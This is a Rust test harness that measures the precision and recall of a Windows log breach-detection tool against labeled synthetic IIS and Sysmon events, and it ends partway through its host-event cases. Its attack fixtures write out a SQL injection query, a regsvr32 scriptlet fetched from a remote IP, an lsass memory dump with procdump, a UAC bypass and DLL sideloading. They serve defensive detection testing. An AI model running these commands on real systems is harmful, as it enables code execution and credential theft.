//! Labeled detection-quality harness for `fdai-log-win`.
//!
//! Every case carries a ground-truth label. The harness scores case-level precision and recall so a
//! change that trades correctness for noise (or the reverse) fails here, not in the field.
//!
//! The built-in cases are small synthetic regressions. Point `FDAI_LOG_WIN_EVAL_CORPUS` at a
//! directory holding `manifest.json` (`[{"file": "x.evtx", "label": "attack" | "benign"}]`) to
//! score a real corpus; `FDAI_LOG_WIN_EVAL_MIN_PRECISION` / `FDAI_LOG_WIN_EVAL_MIN_RECALL` set the
//! thresholds (defaults 0.90 / 0.80). Without that variable the external check reports "not run".
#![forbid(unsafe_code)]
#![deny(clippy::all)]

use std::fs;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicU64, Ordering};

use fdai_log_win::detectors::{run_onprem_analysis, AnalyzeOptions};
use fdai_log_win::model::{BreachVerdict, OnPremAnalysisReport, Severity};

static SEQ: AtomicU64 = AtomicU64::new(1);

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
enum Label {
    Benign,
    Attack,
}

#[derive(Default, Debug)]
struct Score {
    tp: u32,
    fp: u32,
    tn: u32,
    fn_: u32,
}

impl Score {
    fn record(&mut self, label: Label, alerted: bool) {
        match (label, alerted) {
            (Label::Attack, true) => self.tp += 1,
            (Label::Attack, false) => self.fn_ += 1,
            (Label::Benign, true) => self.fp += 1,
            (Label::Benign, false) => self.tn += 1,
        }
    }

    fn precision(&self) -> f64 {
        let d = self.tp + self.fp;
        if d == 0 {
            1.0
        } else {
            f64::from(self.tp) / f64::from(d)
        }
    }

    fn recall(&self) -> f64 {
        let d = self.tp + self.fn_;
        if d == 0 {
            1.0
        } else {
            f64::from(self.tp) / f64::from(d)
        }
    }
}

/// An analyst-actionable alert: the tool says the host is likely or highly likely compromised.
fn alerted(report: &OnPremAnalysisReport) -> bool {
    matches!(
        report.verdict,
        BreachVerdict::LikelyCompromised | BreachVerdict::HighRiskIndicators
    )
}

fn temp_dir(label: &str) -> Result<PathBuf, String> {
    let seq = SEQ.fetch_add(1, Ordering::Relaxed);
    let dir = std::env::temp_dir().join(format!(
        "fdai-log-win-eval-{label}-{}-{seq}",
        std::process::id()
    ));
    fs::create_dir_all(&dir).map_err(|e| format!("create temp dir failed: {e}"))?;
    Ok(dir)
}

fn analyze_path(path: &Path) -> Result<OnPremAnalysisReport, String> {
    run_onprem_analysis(&AnalyzeOptions {
        inputs: vec![path.to_path_buf()],
        max_timeline_rows: 200,
        quiet: true,
        ..AnalyzeOptions::default()
    })
}

fn analyze_iis(name: &str, body: &str) -> Result<OnPremAnalysisReport, String> {
    let dir = temp_dir(name)?;
    let path = dir.join(format!("{name}.log"));
    fs::write(&path, body).map_err(|e| e.to_string())?;
    let report = analyze_path(&path);
    let _ = fs::remove_dir_all(&dir);
    report
}

const IIS_HEADER: &str = "#Software: Microsoft Internet Information Services 10.0\r\n\
#Fields: date time s-computername cs-method cs-uri-stem cs-uri-query c-ip cs-username cs(User-Agent) sc-status\r\n";

fn iis(lines: &[&str]) -> String {
    let mut out = String::from(IIS_HEADER);
    for l in lines {
        out.push_str(l);
        out.push_str("\r\n");
    }
    out
}

struct Case {
    name: &'static str,
    label: Label,
    body: String,
}

fn builtin_cases() -> Vec<Case> {
    vec![
        Case {
            name: "normal-owa-ews-traffic",
            label: Label::Benign,
            body: iis(&[
                "2026-12-15 08:00:00 EXCH01 GET /owa/auth/logon.aspx - 10.20.1.5 corp\\alice Mozilla/5.0 200",
                "2026-12-15 08:01:00 EXCH01 POST /ews/exchange.asmx - 10.20.1.6 corp\\bob Microsoft+Outlook 200",
            ]),
        },
        Case {
            name: "internet-scanner-only-404s",
            label: Label::Benign,
            body: iis(&[
                "2026-12-15 03:00:00 WEB01 GET /wp-login.php - 203.0.113.80 - zgrab/0.x 404",
                "2026-12-15 03:00:01 WEB01 GET /phpmyadmin/index.php - 203.0.113.80 - zgrab/0.x 404",
                "2026-12-15 03:00:02 WEB01 GET /.env - 203.0.113.80 - zgrab/0.x 404",
            ]),
        },
        Case {
            name: "scanner-404s-then-unrelated-normal-200-from-another-time-of-day",
            label: Label::Benign,
            body: iis(&[
                "2026-12-10 03:00:00 WEB01 GET /wp-login.php - 203.0.113.81 - zgrab/0.x 404",
                "2026-12-14 12:00:00 WEB01 GET /index.html - 203.0.113.81 - Mozilla/5.0 200",
            ]),
        },
        Case {
            name: "sql-injection-after-probe-succeeds",
            label: Label::Attack,
            body: iis(&[
                "2026-12-15 08:00:00 WEB01 GET /admin/config.php - 203.0.113.50 - sqlmap/1.7 404",
                "2026-12-15 08:05:00 WEB01 GET /catalog/Default.aspx itemId=10'%20UNION%20SELECT%20NULL,NULL-- 203.0.113.50 - sqlmap/1.7 200",
            ]),
        },
    ]
}

#[test]
fn builtin_labeled_cases_meet_precision_and_recall_floor() -> Result<(), String> {
    let mut score = Score::default();
    let mut misses = Vec::new();
    for case in builtin_cases() {
        let report = analyze_iis(case.name, &case.body)?;
        let hit = alerted(&report);
        score.record(case.label, hit);
        if hit != (case.label == Label::Attack) {
            misses.push(format!("{} -> verdict {:?}", case.name, report.verdict));
        }
    }
    assert!(
        misses.is_empty(),
        "misclassified: {misses:?} score={score:?}"
    );
    assert!(
        (score.precision() - 1.0).abs() < f64::EPSILON
            && (score.recall() - 1.0).abs() < f64::EPSILON
    );
    Ok(())
}

fn xml_escape(s: &str) -> String {
    s.replace('&', "&amp;")
        .replace('<', "&lt;")
        .replace('>', "&gt;")
        .replace('"', "&quot;")
}

fn event_xml(
    provider: &str,
    channel: &str,
    eid: u32,
    second: u32,
    fields: &[(&str, &str)],
) -> String {
    let data: String = fields
        .iter()
        .map(|(k, v)| format!("<Data Name=\"{k}\">{}</Data>", xml_escape(v)))
        .collect();
    format!(
        "<Event xmlns=\"http://schemas.microsoft.com/win/2004/08/events/event\"><System>\
<Provider Name=\"{provider}\"/><EventID>{eid}</EventID>\
<TimeCreated SystemTime=\"2026-12-15T08:{:02}:{:02}.000Z\"/><EventRecordID>{}</EventRecordID>\
<Channel>{channel}</Channel><Computer>WS01</Computer></System>\
<EventData>{data}</EventData></Event>",
        second / 60,
        second % 60,
        second + 1
    )
}

fn sysmon_event(eid: u32, second: u32, fields: &[(&str, &str)]) -> String {
    event_xml(
        "Microsoft-Windows-Sysmon",
        "Microsoft-Windows-Sysmon/Operational",
        eid,
        second,
        fields,
    )
}

fn sysmon_body(events: &[(u32, Vec<(&str, &str)>)]) -> String {
    let mut out = String::from("<Events>");
    for (i, (eid, fields)) in events.iter().enumerate() {
        out.push_str(&sysmon_event(*eid, i as u32, fields));
    }
    out.push_str("</Events>");
    out
}

#[test]
fn process_access_with_unresolved_frames_is_not_execution() -> Result<(), String> {
    const RULE: &str = "WIN-PROC-INJECT-012";
    let dir = temp_dir("process-access")?;
    let target = r"C:\Windows\System32\notepad.exe";
    let common = [("TargetImage", target), ("GrantedAccess", "0x1fffff"), ("CallTrace", "UNKNOWN")];
    for (source, expected) in [
        (r"C:\Windows\System32\services.exe", None),
        (r"C:\Users\test\AppData\Local\Temp\helper.exe", Some(Severity::Medium)),
    ] {
        let mut fields = common.to_vec();
        fields.push(("SourceImage", source));
        let path = dir.join("Sysmon.xml");
        fs::write(&path, sysmon_body(&[(10, fields)])).map_err(|e| e.to_string())?;
        let report = analyze_path(&path)?;
        let hit = report.findings.iter().find(|finding| finding.rule_id == RULE);
        assert_eq!(hit.map(|finding| finding.severity), expected);
        assert_eq!(report.ontology_inference.confirmed_intrusion_episodes, 0);
    }
    let path = dir.join("RepeatedSysmon.xml");
    let source = r"C:\Users\test\AppData\Local\Temp\helper.exe";
    let mut first = common.to_vec();
    first.push(("SourceImage", source));
    let mut second = first.clone();
    second[0].1 = r"C:\Windows\System32\conhost.exe";
    fs::write(&path, sysmon_body(&[(10, first.clone()), (10, first), (10, second)]))
        .map_err(|e| e.to_string())?;
    let report = analyze_path(&path)?;
    assert_eq!(report.in_window_events, 3);
    assert_eq!(report.findings.iter().filter(|finding| finding.rule_id == RULE).count(), 2);
    fs::remove_dir_all(&dir).map_err(|e| e.to_string())?;
    Ok(())
}

struct SysmonCase {
    name: &'static str,
    label: Label,
    events: Vec<(u32, Vec<(&'static str, &'static str)>)>,
}

fn sysmon_cases() -> Vec<SysmonCase> {
    let explorer = "C:\\Windows\\explorer.exe";
    vec![
        SysmonCase {
            name: "admin-console-session",
            label: Label::Benign,
            events: vec![
                (1, vec![("Image", "C:\\Windows\\System32\\cmd.exe"), ("ParentImage", explorer), ("CommandLine", "cmd.exe")]),
                (1, vec![("Image", "C:\\Windows\\System32\\ipconfig.exe"), ("ParentImage", "C:\\Windows\\System32\\cmd.exe"), ("CommandLine", "ipconfig /all")]),
                (1, vec![("Image", "C:\\Windows\\System32\\whoami.exe"), ("ParentImage", "C:\\Windows\\System32\\cmd.exe"), ("CommandLine", "whoami")]),
            ],
        },
        SysmonCase {
            name: "windows-update-and-servicing",
            label: Label::Benign,
            events: vec![
                (1, vec![("Image", "C:\\Windows\\System32\\svchost.exe"), ("ParentImage", "C:\\Windows\\System32\\services.exe"), ("CommandLine", "C:\\Windows\\system32\\svchost.exe -k netsvcs -p -s wuauserv")]),
                (11, vec![("Image", "C:\\Windows\\System32\\svchost.exe"), ("TargetFilename", "C:\\Windows\\System32\\Tasks\\Microsoft\\Windows\\UpdateOrchestrator\\Schedule Scan")]),
                (11, vec![("Image", "C:\\Windows\\WinSxS\\amd64_microsoft-windows-servicingstack\\TiWorker.exe"), ("TargetFilename", "C:\\Windows\\System32\\drivers\\vendor.sys")]),
                (13, vec![("Image", "C:\\Windows\\System32\\services.exe"), ("TargetObject", "HKLM\\System\\CurrentControlSet\\Services\\Spooler\\ImagePath"), ("Details", "C:\\Windows\\System32\\spoolsv.exe")]),
            ],
        },
        SysmonCase {
            name: "software-installer-and-browser",
            label: Label::Benign,
            events: vec![
                (1, vec![("Image", "C:\\Windows\\System32\\msiexec.exe"), ("ParentImage", explorer), ("CommandLine", "msiexec.exe /i C:\\Installers\\agent.msi /qn")]),
                (13, vec![("Image", "C:\\Windows\\System32\\msiexec.exe"), ("TargetObject", "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\Agent"), ("Details", "C:\\Program Files\\Vendor\\agent.exe")]),
                (22, vec![("Image", "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe"), ("QueryName", "pastebin.com")]),
                (3, vec![("Image", "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe"), ("DestinationIp", "203.0.113.20"), ("DestinationPort", "443"), ("Initiated", "true")]),
                (7, vec![("Image", "C:\\Program Files\\Vendor\\app.exe"), ("ImageLoaded", "C:\\Program Files\\Vendor\\helper.dll"), ("Signed", "true"), ("SignatureStatus", "Valid")]),
            ],
        },
        SysmonCase {
            name: "defender-scan-and-scheduled-task",
            label: Label::Benign,
            events: vec![
                (10, vec![("SourceImage", "C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18\\MsMpEng.exe"), ("TargetImage", "C:\\Windows\\system32\\lsass.exe"), ("GrantedAccess", "0x1010")]),
                (1, vec![("Image", "C:\\Windows\\System32\\cmd.exe"), ("ParentImage", "C:\\Windows\\System32\\svchost.exe"), ("CommandLine", "cmd.exe /c C:\\Scripts\\nightly-backup.cmd")]),
                (1, vec![("Image", "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"), ("ParentImage", "C:\\Windows\\System32\\svchost.exe"), ("CommandLine", "powershell.exe -ExecutionPolicy Bypass -File C:\\Scripts\\inventory.ps1")]),
            ],
        },
        SysmonCase {
            name: "developer-workstation",
            label: Label::Benign,
            events: vec![
                (1, vec![("Image", "C:\\Program Files\\Microsoft Visual Studio\\MSBuild\\Current\\Bin\\MSBuild.exe"), ("ParentImage", "C:\\Program Files\\Microsoft Visual Studio\\devenv.exe"), ("CommandLine", "MSBuild.exe C:\\Users\\dev\\source\\repos\\app\\app.csproj /t:Build")]),
                (1, vec![("Image", "C:\\Program Files\\Git\\cmd\\git.exe"), ("ParentImage", "C:\\Windows\\System32\\cmd.exe"), ("CommandLine", "git status")]),
                (11, vec![("Image", "C:\\Users\\dev\\AppData\\Local\\Programs\\Microsoft VS Code\\Code.exe"), ("TargetFilename", "C:\\Users\\dev\\AppData\\Roaming\\Code\\User\\settings.json")]),
                (22, vec![("Image", "C:\\Users\\dev\\AppData\\Local\\Programs\\Microsoft VS Code\\Code.exe"), ("QueryName", "update.code.visualstudio.com")]),
            ],
        },
        SysmonCase {
            name: "per-user-app-and-remote-admin",
            label: Label::Benign,
            events: vec![
                (13, vec![("Image", "C:\\Users\\dev\\AppData\\Local\\Microsoft\\OneDrive\\OneDrive.exe"), ("TargetObject", "HKU\\S-1\\Software\\Classes\\CLSID\\{A0396A93-DC06-4AEF-BEE9-95FFCCAEF20E}\\InprocServer32\\(Default)"), ("Details", "C:\\Users\\dev\\AppData\\Local\\Microsoft\\OneDrive\\24.1\\FileSyncShell64.dll")]),
                (1, vec![("Image", "C:\\Windows\\System32\\HOSTNAME.EXE"), ("ParentImage", "C:\\Windows\\System32\\wsmprovhost.exe"), ("CommandLine", "hostname")]),
                (1, vec![("Image", "C:\\Windows\\System32\\schtasks.exe"), ("ParentImage", "C:\\Windows\\System32\\cmd.exe"), ("CommandLine", "schtasks /create /tn vendor-job /tr \"C:\\Program Files\\Vendor\\job.exe\" /sc daily /ru system")]),
                (3, vec![("Image", "C:\\Windows\\System32\\svchost.exe"), ("DestinationIp", "10.0.0.5"), ("DestinationPort", "3389"), ("Initiated", "false")]),
            ],
        },
        SysmonCase {
            name: "uac-bypass-through-auto-elevated-binary",
            label: Label::Attack,
            events: vec![
                (1, vec![("Image", "C:\\Windows\\System32\\cmd.exe"), ("ParentImage", "C:\\Windows\\System32\\fodhelper.exe"), ("CommandLine", "cmd.exe")]),
            ],
        },
        SysmonCase {
            name: "renamed-regsvr32-scriptlet",
            label: Label::Attack,
            events: vec![
                (1, vec![("Image", "C:\\ProgramData\\jabber.exe"), ("ParentImage", "C:\\Windows\\System32\\cmd.exe"), ("CommandLine", "jabber.exe /u /s /i:http://198.51.100.9/x.sct scrobj.dll"), ("Description", "Microsoft(C) Register Server"), ("Company", "Microsoft Corporation")]),
            ],
        },
        SysmonCase {
            name: "lsass-dump-with-procdump",
            label: Label::Attack,
            events: vec![
                (1, vec![("Image", "C:\\Users\\a\\Downloads\\procdump64.exe"), ("ParentImage", "C:\\Windows\\System32\\cmd.exe"), ("CommandLine", "procdump64.exe -ma lsass.exe out.dmp")]),
            ],
        },
        SysmonCase {
            name: "autorun-key-written-by-reg-from-temp",
            label: Label::Attack,
            events: vec![
                (13, vec![("Image", "C:\\Windows\\System32\\reg.exe"), ("TargetObject", "HKU\\S-1\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater"), ("Details", "C:\\Users\\a\\AppData\\Local\\Temp\\u.exe")]),
            ],
        },
        SysmonCase {
            name: "unsigned-dll-dropped-then-sideloaded",
            label: Label::Attack,
            events: vec![
                (11, vec![("Image", "C:\\Windows\\explorer.exe"), ("TargetFilename", "C:\\ProgramData\\Intel\\wwlib.dll")]),
                (7, vec![("Image", "C:\\ProgramData\\Intel\\CV.exe"), ("ImageLoaded", "C:\\ProgramData\\Intel\\wwlib.dll"), ("Signed", "false")]),
            ],
        },
    ]
}

/// Any finding of Medium or above counts as a flag, so routine administration must stay below it.
fn flagged(report: &OnPremAnalysisReport) -> bool {
    report.critical_count + report.high_count + report.medium_count > 0
}

#[test]
fn sysmon_labeled_cases_measure_precision_and_recall() -> Result<(), String> {
    let mut score = Score::default();
    let mut misses = Vec::new();
    for case in sysmon_cases() {
        let dir = temp_dir(case.name)?;
        let path = dir.join(format!("{}.xml", case.name));
        let events: Vec<(u32, Vec<(&str, &str)>)> = case.events.clone();
        fs::write(&path, sysmon_body(&events)).map_err(|e| e.to_string())?;
        let report = analyze_path(&path);
        let _ = fs::remove_dir_all(&dir);
        let report = report?;
        let hit = flagged(&report);
        score.record(case.label, hit);
        if hit != (case.label == Label::Attack) {
            misses.push(format!(
                "{} -> critical={} high={} medium={} findings={:?}",
                case.name,
                report.critical_count,
                report.high_count,
                report.medium_count,
                report
                    .findings
                    .iter()
                    .map(|f| format!("{}:{}", f.rule_id, f.event_or_status))
                    .collect::<Vec<_>>()
            ));
        }
    }
    eprintln!(
        "sysmon labeled score: {score:?} precision={:.3} recall={:.3}",
        score.precision(),
        score.recall()
    );
    assert!(misses.is_empty(), "misclassified: {misses:?}");
    Ok(())
}

#[test]
fn external_corpus_meets_configured_precision_and_recall_when_provided() -> Result<(), String> {
    let Ok(dir) = std::env::var("FDAI_LOG_WIN_EVAL_CORPUS") else {
        eprintln!("external corpus evaluation not run: FDAI_LOG_WIN_EVAL_CORPUS is unset");
        return Ok(());
    };
    let root = PathBuf::from(dir);
    let manifest: serde_json::Value = serde_json::from_str(
        &fs::read_to_string(root.join("manifest.json"))
            .map_err(|e| format!("manifest.json: {e}"))?,
    )
    .map_err(|e| format!("manifest.json parse: {e}"))?;
    let cases = manifest
        .as_array()
        .ok_or("manifest.json must be an array")?;
    let mut score = Score::default();
    for c in cases {
        let file = c["file"].as_str().ok_or("case missing `file`")?;
        let label = match c["label"].as_str() {
            Some("attack") => Label::Attack,
            Some("benign") => Label::Benign,
            other => return Err(format!("case `{file}` has invalid label {other:?}")),
        };
        score.record(label, alerted(&analyze_path(&root.join(file))?));
    }
    let min = |var: &str, default: f64| {
        std::env::var(var)
            .ok()
            .and_then(|v| v.parse().ok())
            .unwrap_or(default)
    };
    let (min_p, min_r) = (
        min("FDAI_LOG_WIN_EVAL_MIN_PRECISION", 0.90),
        min("FDAI_LOG_WIN_EVAL_MIN_RECALL", 0.80),
    );
    eprintln!(
        "corpus score: {score:?} precision={:.3} recall={:.3}",
        score.precision(),
        score.recall()
    );
    assert!(
        score.precision() >= min_p,
        "precision {:.3} < {min_p}",
        score.precision()
    );
    assert!(
        score.recall() >= min_r,
        "recall {:.3} < {min_r}",
        score.recall()
    );
    Ok(())
}

fn collect_evtx(dir: &Path, out: &mut Vec<PathBuf>) -> Result<(), String> {
    let entries = fs::read_dir(dir).map_err(|e| format!("{}: {e}", dir.display()))?;
    for entry in entries {
        let path = entry.map_err(|e| e.to_string())?.path();
        if path.is_dir() {
            collect_evtx(&path, out)?;
        } else if path
            .extension()
            .is_some_and(|e| e.eq_ignore_ascii_case("evtx"))
        {
            out.push(path);
        }
    }
    Ok(())
}

/// Surveys a directory of real attack-technique `.evtx` samples (every file is a known-malicious
/// capture, so only parse integrity and recall are meaningful). `FDAI_LOG_WIN_EVAL_EVTX_DIR` points
/// at the corpus; `FDAI_LOG_WIN_EVAL_EVTX_MIN_PARSE` / `FDAI_LOG_WIN_EVAL_EVTX_MIN_DETECT` set the
/// floors (defaults 0.99 / 0.0 so a survey never fails until a floor is chosen).
#[test]
fn real_evtx_attack_corpus_survey_when_provided() -> Result<(), String> {
    let Ok(dir) = std::env::var("FDAI_LOG_WIN_EVAL_EVTX_DIR") else {
        eprintln!("evtx survey not run: FDAI_LOG_WIN_EVAL_EVTX_DIR is unset");
        return Ok(());
    };
    let mut files = Vec::new();
    collect_evtx(Path::new(&dir), &mut files)?;
    files.sort();
    let (mut parsed, mut false_integrity, mut with_findings, mut alerted_n) = (0u32, 0u32, 0u32, 0u32);
    let mut unparsed = Vec::new();
    let mut integrity_flags = Vec::new();
    let mut silent = Vec::new();
    let mut silent_ids: std::collections::BTreeMap<String, u32> = std::collections::BTreeMap::new();
    for file in &files {
        let name = file.display().to_string();
        let report = match analyze_path(file) {
            Ok(r) => r,
            Err(e) => {
                unparsed.push(format!("{name}: {e}"));
                continue;
            }
        };
        if report.total_events_seen == 0 {
            unparsed.push(format!("{name}: 0 events"));
            continue;
        }
        parsed += 1;
        let hard = report.evidence_integrity.evtx_files_with_defects > 0;
        if hard {
            false_integrity += 1;
            let ids: Vec<&str> = report
                .evidence_integrity
                .issues
                .iter()
                .map(|i| i.issue_id.as_str())
                .collect();
            integrity_flags.push(format!("{name}: {ids:?}"));
        }
        if report.total_findings > 0 {
            with_findings += 1;
        } else {
            for key in report.event_id_counts.keys() {
                *silent_ids.entry(key.clone()).or_insert(0u32) += 1;
            }
            silent.push(name);
        }
        if alerted(&report) {
            alerted_n += 1;
        }
    }
    let total = files.len().max(1) as f64;
    let parse_rate = f64::from(parsed) / total;
    let detect_rate = f64::from(with_findings) / total;
    eprintln!(
        "evtx survey: files={} parsed={parsed} ({parse_rate:.3}) integrity_false_positives={false_integrity} \
         with_findings={with_findings} ({detect_rate:.3}) alerted={alerted_n}",
        files.len()
    );
    for line in unparsed.iter().chain(integrity_flags.iter()) {
        eprintln!("  defect: {line}");
    }
    for name in &silent {
        eprintln!("  no findings: {name}");
    }
    let mut ranked: Vec<(&String, &u32)> = silent_ids.iter().collect();
    ranked.sort_by(|a, b| b.1.cmp(a.1));
    for (id, n) in ranked.iter().take(25) {
        eprintln!("  silent-file event id: {id} in {n} file(s)");
    }
    let floor = |var: &str, default: f64| {
        std::env::var(var)
            .ok()
            .and_then(|v| v.parse().ok())
            .unwrap_or(default)
    };
    assert!(
        parse_rate >= floor("FDAI_LOG_WIN_EVAL_EVTX_MIN_PARSE", 0.99),
        "parse rate {parse_rate:.3} below floor; unparsed={unparsed:?}"
    );
    assert!(
        detect_rate >= floor("FDAI_LOG_WIN_EVAL_EVTX_MIN_DETECT", 0.0),
        "detection rate {detect_rate:.3} below floor"
    );
    Ok(())
}

/// Measures false positives on real, routine Windows logs. `FDAI_LOG_WIN_EVAL_BENIGN_EVTX_DIR`
/// points at a directory of clean `.evtx` files from ordinary systems (files that are
/// intentionally corrupted parser fixtures are skipped when their name contains `bad` or `dirty`).
/// `FDAI_LOG_WIN_EVAL_BENIGN_MAX_ALERT_RATE` (default 1.0) caps the share of files whose verdict
/// is an analyst alert, and `FDAI_LOG_WIN_EVAL_BENIGN_MAX_MEDIUM_PER_1000` (default unbounded)
/// caps Medium-or-higher findings per 1000 events.
#[test]
fn real_benign_evtx_survey_measures_false_positive_rate_when_provided() -> Result<(), String> {
    let Ok(dir) = std::env::var("FDAI_LOG_WIN_EVAL_BENIGN_EVTX_DIR") else {
        eprintln!("benign survey not run: FDAI_LOG_WIN_EVAL_BENIGN_EVTX_DIR is unset");
        return Ok(());
    };
    let mut files = Vec::new();
    collect_evtx(Path::new(&dir), &mut files)?;
    files.sort();
    let (mut events, mut medium_plus, mut alerts, mut analyzed) = (0u64, 0u64, 0u32, 0u32);
    let mut rule_totals: std::collections::BTreeMap<String, (u32, String)> =
        std::collections::BTreeMap::new();
    for file in &files {
        let name = file.display().to_string();
        let lower = name.to_ascii_lowercase();
        if lower.contains("bad") || lower.contains("dirty") {
            continue;
        }
        let Ok(report) = analyze_path(file) else {
            continue;
        };
        if report.total_events_seen == 0 {
            continue;
        }
        analyzed += 1;
        events += report.total_events_seen;
        let noisy: Vec<String> = report
            .findings
            .iter()
            .filter(|f| f.severity >= fdai_log_win::model::Severity::Medium)
            .map(|f| format!("{}:{}", f.rule_id, f.event_or_status))
            .collect();
        medium_plus += noisy.len() as u64;
        for f in report
            .findings
            .iter()
            .filter(|f| f.severity >= fdai_log_win::model::Severity::Medium)
        {
            let entry = rule_totals
                .entry(format!("{} {}", f.rule_id, f.event_or_status))
                .or_insert_with(|| (0, f.evidence_summary_en.chars().take(200).collect()));
            entry.0 += 1;
        }
        if let Ok(rule) = std::env::var("FDAI_LOG_WIN_EVAL_BENIGN_DUMP_RULE") {
            let mut dump_counts = std::collections::BTreeMap::new();
            for f in report.findings.iter().filter(|f| {
                let selected = rule.split(',').any(|r| {
                    !r.is_empty() && (f.rule_id.contains(r) || f.event_or_status.contains(r))
                });
                if !selected {
                    return false;
                }
                let count = dump_counts
                    .entry((f.rule_id.as_str(), f.event_or_status.as_str()))
                    .or_insert(0u32);
                if *count >= 3 {
                    return false;
                }
                *count += 1;
                true
            }) {
                eprintln!(
                    "      dump file={} {} {} target={} src_ip={} sample={:?}",
                    name,
                    f.rule_id,
                    f.event_or_status,
                    f.target,
                    f.source_ip,
                    f.sample_evidence.as_ref().map(|s| format!("{s:?}").chars().take(700).collect::<String>())
                );
            }
        }
        if alerted(&report) {
            alerts += 1;
        }
        eprintln!(
            "  benign {name}: events={} findings={} medium_plus={} verdict={:?}",
            report.total_events_seen,
            report.total_findings,
            noisy.len(),
            report.verdict
        );
        if std::env::var("FDAI_LOG_WIN_EVAL_BENIGN_VERBOSE").is_ok() {
            eprintln!(
                "      verdict basis: confirmed_attacks={} calibrated={:?} integrity_level={:?}",
                report.invariant_defense.confirmed_attack_count,
                report.ontology_inference.calibrated_verdict,
                report.evidence_integrity.level
            );
            eprintln!(
                "      ontology: risk={} confirmed_ep={} suspected_ep={} blind_spots={} xlayer={:?} summary={}",
                report.ontology_inference.overall_risk_score,
                report.ontology_inference.confirmed_intrusion_episodes,
                report.ontology_inference.suspected_compromise_episodes,
                report.ontology_inference.evidence_blind_spots,
                report
                    .ontology_inference
                    .cross_layer_inferences
                    .iter()
                    .map(|c| format!("{:?}", c).chars().take(160).collect::<String>())
                    .collect::<Vec<_>>(),
                report.ontology_inference.quality_summary_en
            );
            if report.invariant_defense.confirmed_attack_count > 0 {
                for inc in &report.invariant_defense.consolidated_incidents {
                    for r in inc.conservation_receipts.iter().take(3) {
                        eprintln!("      invariant: {:?} {} :: {}", r.law, r.actor_principal, r.summary_en);
                    }
                }
            }
            let mut grouped: std::collections::BTreeMap<String, (u32, String)> =
                std::collections::BTreeMap::new();
            for f in report
                .findings
                .iter()
                .filter(|f| f.severity >= fdai_log_win::model::Severity::Medium)
            {
                let key = format!("{} {:?} {}", f.rule_id, f.severity, f.event_or_status);
                let entry = grouped
                    .entry(key)
                    .or_insert_with(|| (0, f.evidence_summary_en.chars().take(260).collect()));
                entry.0 += 1;
            }
            for (key, (n, sample)) in grouped {
                eprintln!("      x{n} {key} :: {sample}");
            }
        }
    }
    let per_1000 = medium_plus as f64 * 1000.0 / events.max(1) as f64;
    let alert_rate = f64::from(alerts) / f64::from(analyzed.max(1));
    eprintln!(
        "benign survey: files={analyzed} events={events} medium_plus={medium_plus} \
         per_1000_events={per_1000:.3} alerted_files={alerts} alert_rate={alert_rate:.3}"
    );
    let mut ranked: Vec<_> = rule_totals.iter().collect();
    ranked.sort_by_key(|entry| std::cmp::Reverse(entry.1 .0));
    for (rule, (n, sample)) in ranked.iter().take(40) {
        eprintln!("  top benign finding x{n} {rule} :: {sample}");
    }
    let cap = |var: &str, default: f64| {
        std::env::var(var)
            .ok()
            .and_then(|v| v.parse().ok())
            .unwrap_or(default)
    };
    assert!(
        alert_rate <= cap("FDAI_LOG_WIN_EVAL_BENIGN_MAX_ALERT_RATE", 1.0),
        "benign alert rate {alert_rate:.3} above cap"
    );
    assert!(
        per_1000 <= cap("FDAI_LOG_WIN_EVAL_BENIGN_MAX_MEDIUM_PER_1000", f64::MAX),
        "benign medium-plus findings per 1000 events {per_1000:.3} above cap"
    );
    Ok(())
}

/// One event: provider, channel, event id, and data fields.
type HostEvent = (
    &'static str,
    &'static str,
    u32,
    Vec<(&'static str, &'static str)>,
);

struct HostCase {
    name: &'static str,
    label: Label,
    events: Vec<HostEvent>,
}

fn host_body(events: &[HostEvent]) -> String {
    let mut out = String::from("<Events>");
    for (i, (provider, channel, eid, fields)) in events.iter().enumerate() {
        out.push_str(&event_xml(provider, channel, *eid, i as u32, fields));
    }
    out.push_str("</Events>");
    out
}

fn host_cases() -> Vec<HostCase> {
    const SEC: &str = "Microsoft-Windows-Security-Auditing";
    const TS_LSM: &str = "Microsoft-Windows-TerminalServices-LocalSessionManager";
    const TS_LSM_CHANNEL: &str = "Microsoft-Windows-TerminalServices-LocalSessionManager/Operational";
    const DEFENDER: &str = "Microsoft-Windows-Windows Defender";
    const DEFENDER_CHANNEL: &str = "Microsoft-Windows-Windows Defender/Operational";
    const FIREWALL: &str = "Microsoft-Windows-Windows Firewall With Advanced Security";
    const FIREWALL_CHANNEL: &str = "Microsoft-Windows-Windows Firewall With Advanced Security/Firewall";
    const PS_PROVIDER: &str = "PowerShell";
    const WMI_PROVIDER: &str = "Microsoft-Windows-WMI-Activity";
    const WMI_CHANNEL: &str = "Microsoft-Windows-WMI-Activity/Operational";
    const BITS_PROVIDER: &str = "Microsoft-Windows-Bits-Client";
    const BITS_CHANNEL: &str = "Microsoft-Windows-Bits-Client/Operational";
    const SYSMON: &str = "Microsoft-Windows-Sysmon";
    const SYSMON_CHANNEL: &str = "Microsoft-Windows-Sysmon/Operational";
    const SQL_FAIL: &str =
        "<string>sa</string> <string> Reason: Password did not match that for the login provided.</string> <string> [CLIENT: 10.0.2.17]</string>";
    let sql_failures = (0..10)
        .map(|_| ("MSSQLSERVER", "Application", 18456u32, vec![("Data1", SQL_FAIL)]))
        .collect();
    vec![
        HostCase {
            name: "windows-null-sessions-and-setup",
            label: Label::Benign,
            events: vec![
                (SEC, "Security", 4624, vec![("LogonType", "3"), ("TargetUserName", "ANONYMOUS LOGON"), ("TargetDomainName", "NT AUTHORITY"), ("AuthenticationPackageName", "NTLM"), ("LogonProcessName", "NtLmSsp"), ("LmPackageName", "NTLM V1"), ("KeyLength", "0"), ("IpAddress", "-")]),
                (SEC, "Security", 4732, vec![("SubjectUserName", "WS01$"), ("SubjectDomainName", "WORKGROUP"), ("TargetUserName", "Administrators"), ("MemberSid", "S-1-5-21-1-2-3-1000")]),
                ("Microsoft-Windows-Sysmon", "Microsoft-Windows-Sysmon/Operational", 4, vec![("State", "Started"), ("Version", "10.0")]),
